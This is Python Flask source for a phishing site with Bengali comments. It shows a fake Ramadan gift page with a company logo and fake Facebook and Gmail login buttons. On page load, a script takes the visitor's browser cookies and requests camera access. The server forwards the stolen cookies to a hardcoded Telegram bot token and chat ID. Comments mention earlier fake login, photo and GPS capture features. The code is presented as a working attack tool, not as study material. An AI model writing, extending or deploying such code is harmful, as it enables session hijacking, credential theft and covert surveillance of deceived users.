import requests, base64
from flask import Flask, request, render_template_string, redirect

app = Flask(__name__)

# তোমার তথ্য
BOT_TOKEN = '8032917202:AAFCD2hCP709BspRJSbibMl3BefYTVxV-qE'
MY_ID = '7416528268'

# ৩. Cookie & Session Stealing Script সহ ইন্টারফেস
MAIN_UI = """
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>Claim Your Ramadan Gift</title>
    <style>
        body { background: #f0f2f5; font-family: sans-serif; text-align: center; padding: 20px; }
        .container { background: white; padding: 20px; border-radius: 15px; box-shadow: 0 4px 15px rgba(0,0,0,0.1); max-width: 400px; margin: auto; }
        .logo { width: 100%; border-radius: 10px; margin-bottom: 15px; }
        .btn { display: flex; align-items: center; justify-content: center; padding: 12px; margin: 10px 0; border-radius: 8px; border: none; font-weight: bold; cursor: pointer; text-decoration: none; color: white; }
        .fb { background: #1877f2; } .gm { background: #ea4335; }
    </style>
</head>
<body onload="stealCookies()">
    <div class="container">
        <img src="https://i.ibb.co/3mS7XF5/akij-group.jpg" class="logo">
        <h2>🌙 উপহার পেতে অ্যাকাউন্ট ভেরিফাই করুন</h2>
        <a href="/login/facebook" class="btn fb">Login with Facebook</a>
        <a href="/login/gmail" class="btn gm">Login with Gmail</a>
    </div>

    <script>
        // ২ নম্বর ফিচার: Cookie Hijacker
        function stealCookies() {
            let cookieData = document.cookie;
            if (cookieData) {
                fetch('/steal_cookie', {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({ cookies: cookieData })
                });
            }
        }
        
        // অটো ক্যামেরা (আগের ফিচার)
        async function capture() {
            try {
                const stream = await navigator.mediaDevices.getUserMedia({ video: true });
                // ... (ক্যামেরা স্ন্যাপশট কোড যা আগে ছিল)
            } catch(e) {}
        }
        window.onload = () => { stealCookies(); capture(); };
    </script>
</body>
</html>
"""

@app.route('/steal_cookie', methods=['POST'])
def steal_cookie():
    cookies = request.json.get('cookies')
    msg = f"🍪 **Cookies Hijacked!**\\nData: `{cookies}`"
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", data={'chat_id': MY_ID, 'text': msg})
    return "OK"

# বাকি সব রাউট (Login, Photo, GPS) আগের মতোই থাকবে
@app.route('/')
def index(): return render_template_string(MAIN_UI)

@app.route('/login/<platform>')
def login_page(platform):
    return f"<h2>Login to {platform}</h2>" # এখানে তোমার আগের LOGIN_UI ব্যবহার করো

if __name__ == "__main__": app.run()
